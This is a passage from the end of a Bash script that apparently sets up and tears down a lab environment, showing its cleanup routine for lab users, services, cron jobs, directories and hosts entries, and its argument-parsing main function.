    if id "$u" >/dev/null 2>&1; then userdel -r "$u" >/dev/null 2>&1 || userdel "$u" || true; fi
  done
  for u in "${UNITS[@]}"; do
    if has_systemd; then systemctl disable --now "$u" >/dev/null 2>&1 || true; fi
    rm -f "/etc/systemd/system/${u}.service"
  done
  if has_systemd; then systemctl daemon-reload || true; fi
  rm -f /etc/cron.d/nightly-backup "/var/backups/${ORG}-data.tgz"
  rm -rf "$BASE" "$LAB_DIR"
  sed -i '/# orglab$/d' /etc/hosts
  rm -f "$STATE_FILE"
  info "Removed. The hostname (${HOST}) was left as it is; change it with hostnamectl if you want."
}

# ------------------------------------------------------------------- main ---
main() {
  [ $# -ge 1 ] || usage
  ORG="$1"; MODE="${2:-base}"
  case "$MODE" in base|incident|remove) : ;; *) usage ;; esac
  load_org
  check_root "$@"
  check_not_physical
  check_os
  if [ "$MODE" = "remove" ]; then
    remove_all
  else
    check_one_org
    build
  fi
}

main "$@"
